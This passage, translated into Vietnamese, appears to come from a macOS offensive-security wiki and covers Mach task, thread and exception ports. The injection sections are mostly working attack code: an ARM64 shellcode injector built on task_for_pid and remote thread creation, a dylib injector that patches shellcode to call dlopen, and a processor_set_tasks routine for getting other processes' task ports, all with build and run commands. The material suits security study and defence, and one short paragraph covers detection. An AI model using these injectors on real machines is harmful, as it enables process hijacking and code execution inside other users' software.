Từ [đây](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[quyền gửi của chính tác vụ]: Cổng dùng để điều khiển tác vụ này. Dùng để gửi thông điệp tác động đến tác vụ. Đây là cổng được trả về bởi **mach_task_self (xem Các cổng tác vụ bên dưới)**.
- **TASK_BOOTSTRAP_PORT**\[quyền gửi bootstrap]: Cổng bootstrap của tác vụ. Dùng để gửi thông điệp yêu cầu trả về các cổng dịch vụ hệ thống khác.
- **TASK_HOST_NAME_PORT**\[quyền gửi của chính máy chủ]: Cổng dùng để yêu cầu thông tin về máy chủ chứa tác vụ. Đây là cổng được trả về bởi **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[quyền gửi ledger]: Cổng chỉ định nguồn cấp bộ nhớ kernel đã khóa cho tác vụ này.
- **TASK_PAGED_LEDGER_PORT**\[quyền gửi ledger]: Cổng chỉ định nguồn mà tác vụ này lấy bộ nhớ mặc định được quản lý.

### <span class="translation-source-anchor" id="task-ports"></span>Các cổng của tác vụ

Ban đầu, Mach không có “tiến trình” mà có “tác vụ”, được xem như một vùng chứa các luồng gần giống hơn. Khi Mach được hợp nhất với BSD, **mỗi tác vụ được liên kết với một tiến trình BSD**. Do đó, mọi tiến trình BSD đều có các chi tiết cần thiết để hoạt động như một tiến trình, và mọi tác vụ Mach cũng có các thành phần bên trong riêng (ngoại trừ pid 0 không tồn tại, chính là `kernel_task`).

Có hai hàm rất đáng chú ý liên quan đến việc này:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Lấy một quyền SEND đối với cổng tác vụ của tác vụ được xác định bằng `pid`, rồi cấp quyền đó cho `target_task_port` được chỉ định (thường là tác vụ của bên gọi đã dùng `mach_task_self()`, nhưng cũng có thể là một cổng SEND tới một tác vụ khác.)
- `pid_for_task(task, &pid)`: Với quyền SEND tới một tác vụ, tìm PID mà tác vụ này được liên kết.

Để thực hiện các thao tác trong tác vụ, tác vụ cần có quyền `SEND` tới chính nó bằng cách gọi `mach_task_self()` (hàm này dùng `task_self_trap` (28)). Với quyền này, một tác vụ có thể thực hiện một số thao tác như:

- `task_threads`: Lấy quyền SEND đối với tất cả cổng tác vụ của các luồng thuộc tác vụ
- `task_info`: Lấy thông tin về một tác vụ
- `task_suspend/resume`: Tạm ngưng hoặc tiếp tục một tác vụ
- `task_[get/set]_special_port`
- `thread_create`: Tạo một luồng
- `task_[get/set]_state`: Kiểm soát trạng thái tác vụ
- và còn có thể tìm thấy thêm trong [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Lưu ý rằng khi có quyền SEND đối với cổng tác vụ của một **tác vụ khác**, ta có thể thực hiện những thao tác như vậy trên tác vụ đó.

Ngoài ra, cổng tác vụ cũng là cổng **`vm_map`** , cho phép bên gọi **đọc và thao tác với bộ nhớ** bên trong một tác vụ bằng các hàm như `vm_read()` và `vm_write()`. Điều này có nghĩa là một tác vụ có quyền SEND đối với cổng tác vụ của tác vụ khác có thể **tiêm mã vào tác vụ đó**.

Hãy nhớ rằng vì **kernel cũng là một tác vụ**, nếu ai đó lấy được **quyền SEND** đối với **`kernel_task`**, họ sẽ có thể khiến kernel thực thi bất cứ thứ gì (bẻ khóa).

- Gọi `mach_task_self()` để **lấy tên** của cổng này cho tác vụ bên gọi. Cổng này chỉ được **kế thừa** qua **`exec()`**; một tác vụ mới được tạo bằng `fork()` sẽ nhận một cổng tác vụ mới (trường hợp đặc biệt, tác vụ cũng nhận cổng tác vụ mới sau `exec()` trong một tệp nhị phân suid). Cách duy nhất để khởi chạy một tác vụ và lấy cổng của nó là thực hiện [“điệu nhảy hoán đổi cổng”](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) trong khi gọi `fork()`.
- Đây là các hạn chế khi truy cập cổng (từ `macos_task_policy` trong tệp nhị phân `AppleMobileFileIntegrity`):
  - Nếu ứng dụng có **entitlement `com.apple.security.get-task-allow`** , các tiến trình của **cùng người dùng có thể truy cập cổng tác vụ** (thường được Xcode thêm vào để gỡ lỗi). Quy trình **công chứng** sẽ không cho phép điều này trong các bản phát hành chính thức.
  - Các ứng dụng có entitlement **`com.apple.system-task-ports`** có thể lấy **task port của bất kỳ** tiến trình nào, ngoại trừ kernel. Trong các phiên bản cũ, entitlement này có tên là **`task_for_pid-allow`**. Entitlement này chỉ được cấp cho các ứng dụng của Apple.
  - **Root có thể truy cập task port** của các ứng dụng **không** được biên dịch với runtime **được tăng cường bảo mật** (và không phải ứng dụng của Apple).

**Task name port:** Một phiên bản _task port_ không có đặc quyền. Nó tham chiếu đến task, nhưng không cho phép điều khiển task đó. Có vẻ như thứ duy nhất có thể truy cập thông qua nó là `task_info()`.

### <span class="translation-source-anchor" id="thread-ports"></span>Thread Port

Các thread cũng có những port tương ứng, hiển thị với task gọi **`task_threads`** và với processor thông qua `processor_set_threads`. Quyền SEND đối với thread port cho phép sử dụng các hàm thuộc subsystem `thread_act`, chẳng hạn như:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

Bất kỳ thread nào cũng có thể lấy port này bằng cách gọi **`mach_thread_sef`**.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Chèn shellcode vào thread thông qua Task port

Bạn có thể lấy shellcode từ:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**Biên dịch** chương trình trước đó và thêm **entitlement** để có thể chèn mã bằng cùng người dùng (nếu không, bạn sẽ cần dùng **sudo**).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Để cách này hoạt động trên iOS, bạn cần entitlement `dynamic-codesigning` để có thể thực thi vùng nhớ có thể ghi.

### <span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Chèn dylib vào thread thông qua Task port

Trong macOS, **thread** có thể được thao tác thông qua **Mach** hoặc bằng **API `pthread` của POSIX**. Thread được tạo trong lần chèn trước đó được tạo bằng API Mach, vì vậy **nó không tương thích với POSIX**.

Có thể **chèn một shellcode đơn giản** để thực thi lệnh vì shellcode đó **không cần làm việc với các API tương thích POSIX** , mà chỉ cần làm việc với Mach. **Các thao tác chèn phức tạp hơn** sẽ cần **thread** cũng phải **tương thích với POSIX**.

Do đó, để **cải thiện thread** , thread cần gọi **`pthread_create_from_mach_thread`** , hàm này sẽ **tạo một pthread hợp lệ**. Sau đó, pthread mới này có thể **gọi dlopen** để **tải một dylib** từ hệ thống. Như vậy, thay vì viết shellcode mới để thực hiện các hành động khác nhau, ta có thể tải các thư viện tùy chỉnh.<sup>[[2]](#references)</sup>

Bạn có thể tìm thấy **các dylib mẫu** tại đây (ví dụ như dylib tạo nhật ký để bạn có thể theo dõi nhật ký đó):


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Chiếm quyền điều khiển thread thông qua Task port <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

Trong kỹ thuật này, một thread của tiến trình bị chiếm quyền điều khiển:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="task-port-injection-detection"></span>Phát hiện chèn qua Task Port

Khi gọi `task_for_pid` hoặc `thread_create_*`, một bộ đếm trong cấu trúc task của kernel sẽ tăng lên; bộ đếm này có thể được truy cập từ chế độ người dùng bằng cách gọi task_info(task, TASK_EXTMOD_INFO, ...)

## <span class="translation-source-anchor" id="exception-ports"></span>Exception Port

Khi xảy ra ngoại lệ trong một thread, ngoại lệ này được gửi đến exception port được chỉ định cho thread đó. Nếu thread không xử lý ngoại lệ, ngoại lệ sẽ được gửi đến các exception port của task. Nếu tác vụ không xử lý ngoại lệ, ngoại lệ sẽ được gửi đến cổng host do launchd quản lý (tại đó ngoại lệ sẽ được xác nhận). Đây gọi là phân loại ngoại lệ.

Lưu ý rằng cuối cùng, nếu báo cáo không được xử lý đúng cách thì thường nó sẽ được daemon ReportCrash xử lý. Tuy nhiên, một luồng khác trong cùng tác vụ cũng có thể xử lý ngoại lệ; đây là cách các công cụ báo cáo sự cố như `PLCreashReporter` hoạt động.

## <span class="translation-source-anchor" id="other-objects"></span>Các đối tượng khác

### <span class="translation-source-anchor" id="clock"></span>Đồng hồ

Bất kỳ người dùng nào cũng có thể truy cập thông tin về đồng hồ, nhưng để đặt giờ hoặc sửa đổi các cài đặt khác thì cần có quyền root.

Để lấy thông tin, có thể gọi các hàm từ phân hệ `clock` như: `clock_get_time`, `clock_get_attributtes` hoặc `clock_alarm`\
Để sửa đổi các giá trị, có thể dùng phân hệ `clock_priv` với các hàm như `clock_set_time` và `clock_set_attributes`

### <span class="translation-source-anchor" id="processors-and-processor-set"></span>Bộ xử lý và tập bộ xử lý

Các API bộ xử lý cho phép điều khiển một bộ xử lý logic thông qua các hàm như `processor_start`, `processor_exit`, `processor_info` và `processor_get_assignment`.

Ngoài ra, các API **tập bộ xử lý** cung cấp cách nhóm nhiều bộ xử lý thành một nhóm. Có thể lấy tập bộ xử lý mặc định bằng cách gọi **`processor_set_default`**.\
Dưới đây là một số API thú vị để tương tác với tập bộ xử lý:

- `processor_set_statistics`
- `processor_set_tasks`: Trả về một mảng các quyền gửi đến mọi tác vụ trong tập bộ xử lý
- `processor_set_threads`: Trả về một mảng các quyền gửi đến mọi luồng trong tập bộ xử lý
- `processor_set_stack_usage`
- `processor_set_info`

Như đã đề cập trong [**bài viết này**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/), trước đây, điều này cho phép vượt qua cơ chế bảo vệ đã đề cập để lấy các cổng tác vụ trong những tiến trình khác và kiểm soát chúng bằng cách gọi **`processor_set_tasks`** rồi lấy một cổng host trên mỗi tiến trình.<sup>[[10]](#references)</sup>\
Ngày nay, bạn cần quyền root để dùng hàm đó và hàm này được bảo vệ, vì vậy bạn chỉ có thể lấy các cổng này trên những tiến trình không được bảo vệ.<sup>[[10]](#references)</sup>

Bạn có thể thử bằng cách:

<details>

<summary><strong>mã processor_set_tasks</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>Thông tin cơ bản

XPC, viết tắt của XNU (nhân được macOS sử dụng) inter-Process Communication, là một framework dùng để **giao tiếp giữa các tiến trình** trên macOS và iOS. XPC cung cấp cơ chế để thực hiện **các lời gọi phương thức an toàn, bất đồng bộ giữa các tiến trình khác nhau** trong hệ thống. Đây là một phần trong mô hình bảo mật của Apple, cho phép **tạo các ứng dụng phân tách đặc quyền** , trong đó mỗi **thành phần** chỉ chạy với **các quyền cần thiết** để thực hiện công việc, qua đó hạn chế thiệt hại tiềm tàng do một tiến trình bị xâm nhập.

Để biết thêm thông tin về cách thức **hoạt động của giao tiếp này** và cách nó **có thể có lỗ hổng** , hãy xem:


{{#ref}}
macos-xpc/
{{#endref}}

## <span class="translation-source-anchor" id="mig---mach-interface-generator"></span>MIG - Bộ tạo giao diện Mach

MIG được tạo ra để **đơn giản hóa việc tạo mã Mach IPC** . Lý do là phần lớn công việc lập trình RPC đều gồm những thao tác giống nhau (đóng gói đối số, gửi thông điệp, giải đóng gói dữ liệu ở máy chủ...).

